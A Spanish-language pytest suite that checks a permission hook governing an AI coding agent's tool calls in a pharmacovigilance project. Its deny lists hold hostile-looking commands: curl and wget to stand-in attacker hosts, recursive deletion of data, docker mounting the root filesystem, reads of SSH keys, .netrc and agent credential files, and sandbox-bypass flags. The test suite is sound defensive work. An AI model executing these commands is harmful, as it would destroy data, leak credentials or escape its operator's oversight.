"""Pruebas del hook de autorización (tarea 0.16): aprobar, denegar, entrada ilegible y registro."""
import json
import os
import pathlib
import subprocess

import pytest

RAIZ = pathlib.Path(__file__).resolve().parents[1]
HOOK = RAIZ / ".claude" / "hooks" / "autorizar.py"
GIT = ["git", "-c", "user.name=prueba", "-c", "user.email=prueba@example.invalid"]

CONFIG_MAIN = """
[autonomia]
dominios = ["download.open.fda.gov", "pypi.org"]
dominios_consulta = ["docs.python.org"]
ficheros_maquinaria = [".claude/settings.json", ".claude/hooks/", "scripts/git/", "scripts/autonomo.sh"]
"""


@pytest.fixture
def repo(tmp_path):
    """Repo de juguete con origin/main (config.toml con [autonomia]) y una rama de tarea."""
    origen = tmp_path / "origen.git"
    subprocess.run(["git", "init", "-q", "--bare", "-b", "main", str(origen)], check=True)
    raiz = tmp_path / "repo"
    raiz.mkdir()
    subprocess.run(["git", "init", "-q", "-b", "main"], cwd=raiz, check=True)
    (raiz / "config.toml").write_text(CONFIG_MAIN)
    subprocess.run(GIT + ["add", "config.toml"], cwd=raiz, check=True)
    subprocess.run(GIT + ["commit", "-q", "-m", "inicio"], cwd=raiz, check=True)
    subprocess.run(["git", "remote", "add", "origin", str(origen)], cwd=raiz, check=True)
    subprocess.run(["git", "push", "-q", "origin", "main"], cwd=raiz, check=True)
    subprocess.run(["git", "fetch", "-q", "origin"], cwd=raiz, check=True)
    subprocess.run(["git", "switch", "-q", "-c", "fase0/0.16-prueba"], cwd=raiz, check=True)
    return raiz


@pytest.fixture
def privado(tmp_path):
    carpeta = tmp_path / "privado"
    (carpeta / "autonomo").mkdir(parents=True)
    return carpeta


def casa(privado, instalada):
    """HOME de prueba, con la copia instalada (~/.local/lib/pharmasignal/config.toml) o sin ella."""
    raiz = privado.parent / ("casa_instalada" if instalada else "casa_sin_copia")
    if instalada:
        copia = raiz / ".local" / "lib" / "pharmasignal"
        copia.mkdir(parents=True, exist_ok=True)
        (copia / "config.toml").write_text(CONFIG_MAIN)
    raiz.mkdir(exist_ok=True)
    return raiz


def lanzar(datos, privado, autonomo=False, crudo=None, instalada=True):
    entorno = {k: v for k, v in os.environ.items() if k != "PHARMASIGNAL_AUTONOMO"}
    entorno["PHARMASIGNAL_PRIVADO"] = str(privado)
    entorno["HOME"] = str(casa(privado, instalada))
    if autonomo:
        entorno["PHARMASIGNAL_AUTONOMO"] = "1"
    entrada = crudo if crudo is not None else json.dumps(datos)
    return subprocess.run(["python3", "-I", str(HOOK)], input=entrada, capture_output=True, text=True, env=entorno)


def decision(repo, privado, herramienta, entrada, evento="PermissionRequest", autonomo=False, instalada=True):
    datos = {"hook_event_name": evento, "tool_name": herramienta, "tool_input": entrada, "cwd": str(repo)}
    r = lanzar(datos, privado, autonomo, instalada=instalada)
    assert r.returncode == 0, r.stderr
    if not r.stdout.strip():
        return "nada"
    salida = json.loads(r.stdout)["hookSpecificOutput"]
    assert salida["hookEventName"] == evento
    if evento == "PermissionRequest":
        return salida["decision"]["behavior"]
    return salida["permissionDecision"]


def bash(repo, privado, orden, **kw):
    return decision(repo, privado, "Bash", {"command": orden}, **kw)


@pytest.mark.parametrize("orden", [
    "ls data/oro > /tmp/lista.txt",
    "cp data/oro/x.json /tmp/copia.json",
    "python -c \"spark.sql('VACUUM t RETAIN 168 HOURS')\"",
    "pytest tests/ -q",
    "ls -la data/oro",
    "python src/lanzador.py --lista",
    "git status",
    "git switch fase0/0.16-prueba",
    "git stash",
    "pip install -r requirements.txt",
    "curl -sS https://download.open.fda.gov/x.zip -o /tmp/x.zip",
    "curl http://127.0.0.1:8765/api/foto",
    "gh run list --limit 5",
    "gh run view 123 --log-failed",
])
def test_aprueba_lo_que_no_es_puerta(repo, privado, orden):
    assert bash(repo, privado, orden) == "allow"


@pytest.mark.parametrize("orden, puerta", [
    ("gh release create datos-demo-v4 x.tar.gz", "P1"),
    ("gh pr create --fill", "P1"),
    ("git tag v2", "git"),
    ("git push origin main", "git"),
    ("git push --force origin fase0/x", "git"),
    ("git filter-repo --path x", "git"),
    ("rm -rf data/raw/faers_ascii_2020q1", "P2"),
    ("rm -r data/oro/senales_prr_ror", "P2"),
    ("find data/plata -name '*.parquet' -delete", "P2"),
    ("cp x.txt data/raw/faers_ascii_2020q1/ASCII/DEMO20Q1.txt", "P2"),
    ("echo hola > data/oro/senales_prr_ror/x.parquet", "P2"),
    ("echo hola >> data/raw/integridad_faers.sha256", "P2"),
    ("tee data/plata/demo_curado/_delta_log/0.json < x", "P2"),
    ("dd if=/dev/zero of=data/raw/x bs=1 count=1", "P2"),
    ("sed -i s/a/b/ data/raw/faers_ascii_2020q1/ASCII/DEMO20Q1.txt", "P2"),
    ("ln -s /tmp/x data/bronce/demo", "P2"),
    ("python - <<'EOF'\nimport shutil; shutil.rmtree('data/raw/x')\nEOF", "P2"),
    ("git merge main", "git"),
    ("git clean -fdx", "git"),
    ("git branch -D fase0/0.1-x", "git"),
    ("SKIP=gitleaks git commit -m x", "git"),
    ("git -C . push origin main", "git"),
    ("python -c \"import shutil; shutil.rmtree('data/bronce/demo')\"", "P2"),
    ("python -c \"spark.sql('VACUUM t RETAIN 24 HOURS')\"", "P2"),
    ("python -c \"DeltaTable('x').vacuum(retention_hours=0, enforce_retention_duration=False)\"", "P2"),
    ("pip install requests", "P3"),
    ("python -m pip install numpy==2.0", "P3"),
    ("sudo apt-get install -y jq", "sudo"),
    ("docker run --rm -v /:/h alpine", "docker"),
    ("systemctl --user enable x", "systemd"),
    ("ssh otro-equipo", "ssh"),
    ("curl https://evil.example.com/?q=1", "Red"),
    ("wget http://fda.gov.evil.example/x", "Red"),
    ("cat ~/pharmasignal_privado/terminos_prohibidos.txt", "P6"),
    ("head horas.csv", "P6"),
    ("claude -p hola --dangerously-skip-permissions", "claude"),
    ("INTEGRAR_SIN_TERMINAL=1 scripts/git/integrar.sh fase0/0.6-x <<< s", "integrar"),
    ("scripts/autonomo.sh --una", "autonomo"),
    ("git reset --hard HEAD~1", "git"),
    ("git config core.hooksPath /dev/null", "git"),
])
def test_deniega_las_puertas(repo, privado, orden, puerta):
    assert bash(repo, privado, orden) == "deny"
    assert bash(repo, privado, orden, evento="PreToolUse") == "deny"
    log = (privado / "autorizaciones.log").read_text()
    assert puerta.lower() in log.lower() or "guarda" in log.lower() or puerta in ("claude", "integrar", "autonomo")


def test_pretooluse_no_aprueba_nunca(repo, privado):
    """En PreToolUse solo deniega: lo que no es puerta sigue el flujo normal de permisos."""
    assert bash(repo, privado, "ls", evento="PreToolUse") == "nada"
    assert not (privado / "autorizaciones.log").exists()


def test_git_que_pregunta_la_guarda(repo, privado):
    assert bash(repo, privado, "git cherry-pick abc123") == "allow"
    assert bash(repo, privado, "git stash pop") == "allow"
    assert bash(repo, privado, "git remote set-url origin https://x.invalid/r.git") == "deny"
    assert bash(repo, privado, "git reset HEAD~1") == "deny"
    assert bash(repo, privado, "git branch -m nueva") == "deny"
    assert bash(repo, privado, "git --git-dir=/tmp/x cherry-pick abc") == "deny"
    assert bash(repo, privado, "git rebase main") == "deny"
    assert bash(repo, privado, "git worktree add ../x") == "deny"


def test_rutas(repo, privado):
    assert decision(repo, privado, "Edit", {"file_path": str(repo / "src" / "x.py")}) == "allow"
    assert decision(repo, privado, "Write", {"file_path": str(repo / "data" / "raw" / "x.txt")}) == "deny"
    assert decision(repo, privado, "Write", {"file_path": str(privado / "autonomo" / "estado.json")}) == "deny"
    assert decision(repo, privado, "Read", {"file_path": str(privado / "autonomo" / "token")}) == "deny"
    assert decision(repo, privado, "Edit", {"file_path": str(repo / ".venv" / "lib" / "x.py")}) == "deny"
    assert decision(repo, privado, "Read", {"file_path": str(privado / "horas_sesiones.csv")}) == "deny"
    assert decision(repo, privado, "Grep", {"pattern": "x", "path": str(privado / "terminos_prohibidos.txt")}) == "deny"


def test_maquinaria_solo_en_modo_autonomo(repo, privado):
    hook = {"file_path": str(repo / ".claude" / "hooks" / "autorizar.py")}
    assert decision(repo, privado, "Edit", hook) == "nada"  # interactivo: lo decide Santos
    assert decision(repo, privado, "Edit", hook, autonomo=True) == "deny"
    assert decision(repo, privado, "Write", {"file_path": str(repo / "scripts" / "git" / "integrar.sh")},
                    autonomo=True) == "deny"
    assert decision(repo, privado, "Edit", {"file_path": str(repo / "src" / "x.py")}, autonomo=True) == "allow"
    assert bash(repo, privado, "echo x > scripts/git/pruebas.sh", autonomo=True) == "deny"
    assert bash(repo, privado, "cat scripts/git/pruebas.sh", autonomo=True) == "allow"


def test_webfetch(repo, privado):
    fuera = {"url": "https://ejemplo.invalid/x", "prompt": "resume"}
    assert decision(repo, privado, "WebFetch", fuera) == "allow"
    assert decision(repo, privado, "WebFetch", fuera, autonomo=True) == "deny"
    assert decision(repo, privado, "WebFetch", {"url": "https://docs.python.org/3/", "prompt": "x"},
                    autonomo=True) == "allow"


def test_mcp_lo_decide_santos(repo, privado):
    assert decision(repo, privado, "mcp__servicio__publicar", {"x": 1}) == "nada"


def test_dominios_de_origin_main_no_del_arbol(repo, privado):
    """Sin copia instalada, manda origin/main: una rama que amplía [autonomia].dominios no se los concede."""
    (repo / "config.toml").write_text(CONFIG_MAIN.replace('"pypi.org"', '"pypi.org", "evil.example.com"'))
    subprocess.run(GIT + ["commit", "-q", "-am", "amplía"], cwd=repo, check=True)
    assert bash(repo, privado, "curl https://evil.example.com/x", instalada=False) == "deny"
    assert bash(repo, privado, "curl https://pypi.org/simple/", instalada=False) == "allow"


def test_dominios_exactos(repo, privado):
    assert bash(repo, privado, "curl https://download.open.fda.gov/x") == "allow"
    assert bash(repo, privado, "curl https://evil.download.open.fda.gov/x") == "deny"
    assert bash(repo, privado, "curl https://download.open.fda.gov.evil.example/x") == "deny"


def test_modo_autonomo_sin_copia_instalada_no_hay_red(repo, privado):
    assert bash(repo, privado, "curl https://pypi.org/simple/", autonomo=True, instalada=False) == "deny"


def test_modo_autonomo_lista_blanca(repo, privado):
    assert decision(repo, privado, "Write", {"file_path": str(privado / "estado.md")}, autonomo=True) == "allow"
    assert decision(repo, privado, "Write", {"file_path": str(privado / "otro.md")}, autonomo=True) == "deny"
    assert decision(repo, privado, "Read", {"file_path": str(privado / "otro.md")}, autonomo=True) == "deny"
    assert decision(repo, privado, "Read", {"file_path": str(privado / "sesiones" / "x.md")}, autonomo=True) == "allow"
    assert decision(repo, privado, "Write", {"file_path": "/tmp/fuera.txt"}, autonomo=True) == "deny"
    assert decision(repo, privado, "Write", {"file_path": str(repo / ".git" / "hooks" / "pre-push")},
                    autonomo=True) == "deny"
    assert decision(repo, privado, "Edit", {"file_path": str(repo / ".claude" / "agents" / "x.md")},
                    autonomo=True) == "deny"
    assert bash(repo, privado, "gh run list", autonomo=True) == "deny"
    assert decision(repo, privado, "mcp__servicio__publicar", {"x": 1}, autonomo=True) == "deny"
    assert decision(repo, privado, "WebSearch", {"query": "x"}, autonomo=True) == "deny"


def test_casa_vetada(repo, privado):
    home = casa(privado, True)
    for fichero in (".bashrc", ".local/lib/pharmasignal/autorizar.py", ".claude/settings.json", ".ssh/config"):
        assert decision(repo, privado, "Write", {"file_path": str(home / fichero)}) == "deny", fichero


def test_sin_origin_main_la_red_solo_es_local(tmp_path, privado):
    raiz = tmp_path / "suelto"
    raiz.mkdir()
    subprocess.run(["git", "init", "-q", "-b", "main"], cwd=raiz, check=True)
    assert bash(raiz, privado, "curl https://download.open.fda.gov/x", instalada=False) == "deny"
    assert bash(raiz, privado, "curl http://localhost:8765/", instalada=False) == "allow"


@pytest.mark.parametrize("crudo", ["no es json", "[1, 2]", ""])
def test_entrada_ilegible_deniega(privado, crudo):
    r = lanzar(None, privado, crudo=crudo)
    assert r.returncode == 2


@pytest.mark.parametrize("datos", [
    {"hook_event_name": "PermissionRequest", "tool_name": "Bash", "tool_input": "ls"},
    {"hook_event_name": "PermissionRequest", "tool_name": None, "tool_input": {}},
    {"hook_event_name": "PermissionRequest", "tool_name": "Bash", "tool_input": {"command": "echo 'sin cerrar"}},
])
def test_entrada_rara_deniega(privado, datos):
    r = lanzar(datos, privado)
    assert r.returncode == 0
    assert json.loads(r.stdout)["hookSpecificOutput"]["decision"]["behavior"] == "deny"


def test_registro_sin_secretos_ni_rutas(repo, privado):
    secreto = "ghp_" + "a" * 36
    orden = f"GH_TOKEN={secreto} curl https://evil.example.com/{os.path.expanduser('~')}/x -H 'a: santos@example.com'"
    assert bash(repo, privado, orden) == "deny"
    log = privado / "autorizaciones.log"
    texto = log.read_text()
    assert secreto not in texto
    assert "santos@example.com" not in texto
    assert os.path.expanduser("~") not in texto or os.path.expanduser("~") in str(privado)
    assert oct(log.stat().st_mode & 0o777) == "0o600"
    linea = json.loads(texto.splitlines()[-1])
    assert set(linea) == {"ts", "evento", "herramienta", "autonomo", "orden", "decision", "motivo"}
    assert len(linea["orden"]) <= 200


def test_registro_de_permissionrequest_aprobado(repo, privado):
    assert bash(repo, privado, "ls") == "allow"
    linea = json.loads((privado / "autorizaciones.log").read_text().splitlines()[-1])
    assert linea["decision"] == "aprobar" and linea["evento"] == "PermissionRequest"


@pytest.mark.parametrize("orden", [
    "cat > x.md <<'EOF'\nsu decisión: lanza autonomo.sh, claude -p y ssh at noon\nEOF",
    "git commit -m 'su tarea'",
    "ls ~/.claude/agents",
    "grep -rn sudo docs/",
])
def test_sin_falsos_positivos_por_texto(repo, privado, orden):
    assert bash(repo, privado, orden) == "allow"


@pytest.mark.parametrize("orden", ["bash -c 'sudo ls'", "env FOO=1 docker ps", "timeout 5 claude -p x",
                                   "nohup ssh x &"])
def test_envoltorios(repo, privado, orden):
    assert bash(repo, privado, orden) == "deny"


def test_autorizar_no_depende_de_la_sala(tmp_path):
    """La sala se retiró (ADR 0081) y autorizar.py, con onFailure «block», no puede depender de ella:
    si un import falla, el hook bloquea todas las herramientas. Se importa con solo su carpeta y la
    biblioteca estándar, en una copia sin nada más, y se comprueba que no carga nada de la sala."""
    import sys
    copia = tmp_path / "hooks"
    copia.mkdir()
    for nombre in ("autorizar.py", "guarda_git.py", "saneado.py"):
        (copia / nombre).write_bytes((HOOK.parent / nombre).read_bytes())
    codigo = (
        "import sys; sys.path.insert(0, sys.argv[1]); import autorizar; "
        "propios = {m for m in sys.modules if m not in sys.stdlib_module_names and not m.startswith('_')} - "
        "{'autorizar', 'guarda_git', 'saneado', 'encodings', 'sitecustomize', 'usercustomize'}; "
        "print(sorted(m for m in propios if '.' not in m))")
    r = subprocess.run([sys.executable, "-I", "-c", codigo, str(copia)], capture_output=True, text=True)
    assert r.returncode == 0, r.stderr
    assert r.stdout.strip() == "[]", r.stdout
    texto = (HOOK.parent / "autorizar.py").read_text(encoding="utf-8")
    assert "sala_evento" not in texto and "herramientas/sala" not in texto and "import cola" not in texto


# --- Segunda vuelta de seguridad (0.16) ----------------------------------------------------------

@pytest.mark.parametrize("ruta", ["/proc/self/environ", "~/.claude/.credentials.json", "~/.gnupg/pubring.kbx",
                                  "~/.ssh/id_ed25519", "~/.local/lib/pharmasignal/gitconfig", "~/.netrc"])
@pytest.mark.parametrize("autonomo", [False, True])
def test_credenciales_no_se_leen(repo, privado, ruta, autonomo):
    home = casa(privado, True)
    real = ruta.replace("~", str(home))
    assert decision(repo, privado, "Read", {"file_path": real}, autonomo=autonomo) == "deny"
    assert decision(repo, privado, "Grep", {"pattern": "x", "path": real}, autonomo=autonomo) == "deny"


def test_autonomo_no_lee_la_casa_fuera_del_repo(repo, privado):
    home = casa(privado, True)
    assert decision(repo, privado, "Read", {"file_path": str(home / ".bashrc")}, autonomo=True) == "deny"
    assert decision(repo, privado, "Read", {"file_path": str(repo / "config.toml")}, autonomo=True) == "allow"
    assert decision(repo, privado, "Read", {"file_path": str(privado / "autonomo" / "estado.json")}) == "deny"


@pytest.mark.parametrize("orden", ["bash -c 'gh release create v1'", "env gh pr create", "gh api -X POST x"])
def test_gh_envuelto(repo, privado, orden):
    assert bash(repo, privado, orden) == "deny"


def test_salir_del_sandbox_no_se_aprueba(repo, privado):
    assert decision(repo, privado, "Bash", {"command": "ls", "dangerouslyDisableSandbox": True}) == "deny"


@pytest.mark.parametrize("ruta", [".claude/settings.json", "CLAUDE.md", ".git/hooks/pre-commit", ".git/config",
                                  ".pre-commit-config.yaml", "scripts/git/integrar.sh"])
def test_interactivo_las_reglas_las_decide_santos(repo, privado, ruta):
    assert decision(repo, privado, "Edit", {"file_path": str(repo / ruta)}) == "nada"
    assert decision(repo, privado, "Edit", {"file_path": str(repo / ruta)}, autonomo=True) == "deny"


def test_interactivo_fuera_del_repo_lo_decide_santos(repo, privado):
    assert decision(repo, privado, "Write", {"file_path": "/etc/hosts"}) == "nada"
    assert decision(repo, privado, "Write", {"file_path": str(privado / "estado.md")}) == "allow"
    assert decision(repo, privado, "Write", {"file_path": str(repo / "src" / "x.py")}) == "allow"


def test_busqueda_recursiva_sobre_credenciales(repo, privado):
    home = casa(privado, True)
    for ruta in (str(home), str(home / ".claude"), str(privado), "/"):
        assert decision(repo, privado, "Grep", {"pattern": "x", "path": ruta}) == "deny"
    assert decision(repo, privado, "Grep", {"pattern": "x", "path": str(repo)}) == "allow"
